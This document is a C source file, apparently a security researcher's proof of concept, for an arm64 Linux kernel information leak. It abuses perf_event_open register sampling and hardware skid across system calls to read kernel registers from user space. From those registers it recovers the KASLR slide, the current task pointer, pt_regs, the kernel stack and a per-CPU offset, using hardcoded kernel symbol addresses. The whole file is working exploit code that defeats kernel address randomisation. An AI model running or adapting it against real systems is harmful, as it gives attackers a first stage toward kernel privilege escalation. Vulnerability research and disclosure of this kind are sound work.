// SPDX-License-Identifier: GPL-2.0-only
// UNNUM-0211c538cc7b fast perf hardware-skid register/IP leak (Shell domain).
//
// perf_event_open(exclude_kernel=1) + PERF_SAMPLE_REGS_INTR: a PMI skid
// across svc lands in el0_svc's local_daif_restore() with kernel registers.
// This probe leaks, in one sample:
//   slide            <- PC (local_daif_restore+0xc) / x10 / x30 / x18
//   current          <- x20 (= x28, SP_EL0 at el0_svc entry)
//   &pt_regs         <- x19 (el0_svc's saved x0 = pt_regs)
//   kernel stack     <- x29 / SP (x31) = pt_regs - 0x30
//   per-CPU offset   <- x8 (this_cpu_vector+0x1b8+per_cpu_offset)
//
// Usage: probe_0211_fast [sample_period] [max_tries]
#define _GNU_SOURCE
#include <errno.h>
#include <linux/perf_event.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

#define RING_PAGES 4
#define KERN_LO 0xffffffc080000000ULL
#define KERN_HI 0xffffffff00000000ULL

/* Selected registers: x8, x10, x18, x19, x20, x28, x29, x30, SP, PC. */
#define REGMASK ((1ULL << 8) | (1ULL << 10) | (1ULL << 18) | (1ULL << 19) | \
                 (1ULL << 20) | (1ULL << 28) | (1ULL << 29) | (1ULL << 30) | \
                 (1ULL << 31) | (1ULL << 32))
static const int reg_bits[] = { 8, 10, 18, 19, 20, 28, 29, 30, 31, 32 };

static const uint64_t link_sites[] = {
    0xffffffc0800c10bcULL, /* local_daif_restore+0xc (PC) */
    0xffffffc0813698c4ULL, /* el0t_64_sync_handler+0x7c (x10) */
    0xffffffc0813699acULL, /* el0_svc+0x34 (x30) */
    0xffffffc0826fe240ULL, /* init_shadow_call_stack (x18) */
};

static uint64_t now_ns(void)
{
    struct timespec ts;

    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec;
}

static long pe_open(struct perf_event_attr *a, pid_t pid, int cpu, int grp,
                    unsigned long fl)
{
    return syscall(SYS_perf_event_open, a, pid, cpu, grp, fl);
}

static void ring_copy(void *dst, const char *ring, size_t ring_sz,
                      uint64_t off, size_t len)
{
    size_t o = (size_t)(off % ring_sz);

    if (o + len <= ring_sz) {
        memcpy(dst, ring + o, len);
    } else {
        size_t n = ring_sz - o;

        memcpy(dst, ring + o, n);
        memcpy((char *)dst + n, ring, len - n);
    }
}

static uint64_t slide_from_addr(uint64_t addr)
{
    size_t i;

    for (i = 0; i < sizeof(link_sites) / sizeof(link_sites[0]); i++) {
        if (addr >= link_sites[i]) {
            uint64_t s = addr - link_sites[i];

            if ((s & 0x1fffffULL) == 0 && s <= 0x4000000000ULL)
                return s;
        }
    }
    return 0;
}

int main(int argc, char **argv)
{
    struct perf_event_attr a;
    struct perf_event_mmap_page *meta;
    char *ring;
    size_t pg, data_sz;
    void *map;
    int fd;
    uint64_t period = argc > 1 ? strtoull(argv[1], NULL, 0) : 1000;
    int max_tries = argc > 2 ? atoi(argv[2]) : 4000;
    uint64_t t0, slide = 0, first_ts = 0;
    uint64_t regs[10] = { 0 };
    uint64_t cur = 0, pt_regs = 0, kstack = 0, percpu_x8 = 0, pc = 0;
    int tries, samples = 0, got = 0;
    volatile unsigned long sink = 0;

    memset(&a, 0, sizeof(a));
    a.size = sizeof(a);
    a.type = PERF_TYPE_HARDWARE;
    a.config = PERF_COUNT_HW_CPU_CYCLES;
    a.exclude_kernel = 1;
    a.exclude_callchain_kernel = 0;
    a.sample_period = period;
    a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_CALLCHAIN |
                    PERF_SAMPLE_REGS_INTR;
    a.sample_regs_intr = REGMASK;
    a.wakeup_events = 1;

    t0 = now_ns();
    fd = (int)pe_open(&a, 0, -1, -1, PERF_FLAG_FD_CLOEXEC);
    if (fd < 0) {
        printf("FAST0211_FAIL errno=%d (%s)\n", errno, strerror(errno));
        return 1;
    }
    pg = (size_t)sysconf(_SC_PAGESIZE);
    data_sz = RING_PAGES * pg;
    map = mmap(NULL, pg + data_sz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (map == MAP_FAILED) {
        printf("FAST0211_FAIL mmap errno=%d\n", errno);
        return 1;
    }
    meta = map;
    ring = (char *)map + pg;

    for (tries = 0; tries < max_tries && !got; tries++) {
        int i;
        uint64_t head, tail;

        for (i = 0; i < 16; i++) {
            sink += (unsigned long)i;
            (void)syscall(SYS_getpid);
        }
        head = meta->data_head;
        __sync_synchronize();
        tail = meta->data_tail;
        while (tail < head) {
            struct perf_event_header hdr;
            unsigned char rec[4096];

            ring_copy(&hdr, ring, data_sz, tail, sizeof(hdr));
            if (hdr.size < sizeof(hdr) || hdr.size > sizeof(rec))
                break;
            ring_copy(rec, ring, data_sz, tail, hdr.size);
            if (hdr.type == PERF_RECORD_SAMPLE) {
                unsigned char *p = rec + sizeof(hdr);
                unsigned char *end = rec + hdr.size;
                uint64_t ip, nr, abi, k;

                samples++;
                if (p + 16 > end)
                    goto next;
                memcpy(&ip, p, 8);
                p += 8;
                memcpy(&nr, p, 8);
                p += 8;
                if (p + nr * 8 + 8 > end)
                    goto next;
                p += nr * 8; /* callchain */
                memcpy(&abi, p, 8);
                p += 8;
                if (abi != 2) /* AARCH64 ABI */
                    goto next;
                for (k = 0; k < sizeof(reg_bits) / sizeof(reg_bits[0]); k++) {
                    uint64_t v;

                    if (p + 8 > end)
                        goto next;
                    memcpy(&v, p, 8);
                    p += 8;
                    regs[k] = v;
                }
                pc = ip;
                if (pc >= KERN_LO && pc < KERN_HI) {
                    slide = slide_from_addr(pc);
                    if (!slide)
                        slide = slide_from_addr(regs[1]); /* x10 */
                    if (!slide)
                        slide = slide_from_addr(regs[7]); /* x30 */
                    if (!slide)
                        slide = slide_from_addr(regs[2]); /* x18 */
                    cur = regs[4];      /* x20 */
                    pt_regs = regs[3];  /* x19 */
                    kstack = regs[8];   /* SP */
                    percpu_x8 = regs[0]; /* x8 */
                    got = 1;
                    first_ts = now_ns();
                    goto done;
                }
            }
next:
            tail += hdr.size;
        }
        meta->data_tail = tail;
    }
done:
    if (got && !first_ts)
        first_ts = now_ns();
    printf("FAST0211 period=%llu tries=%d samples=%d slide=0x%llx "
           "current=0x%llx pt_regs=0x%llx kstack=0x%llx percpu_x8=0x%llx "
           "pc=0x%llx latency_us=%llu\n",
           (unsigned long long)period, tries, samples,
           (unsigned long long)slide, (unsigned long long)cur,
           (unsigned long long)pt_regs, (unsigned long long)kstack,
           (unsigned long long)percpu_x8, (unsigned long long)pc,
           (unsigned long long)((first_ts - t0) / 1000));
    close(fd);
    if (got && argc > 3) {
        int hold = atoi(argv[3]);

        if (hold > 0) {
            printf("HOLD pid=%d current=0x%llx comm_addr=0x%llx sleep=%d\n",
                   getpid(), (unsigned long long)cur,
                   (unsigned long long)(cur + 0x918ULL), hold);
            fflush(stdout);
            sleep((unsigned)hold);
        }
    }
    return got ? 0 : 2;
}
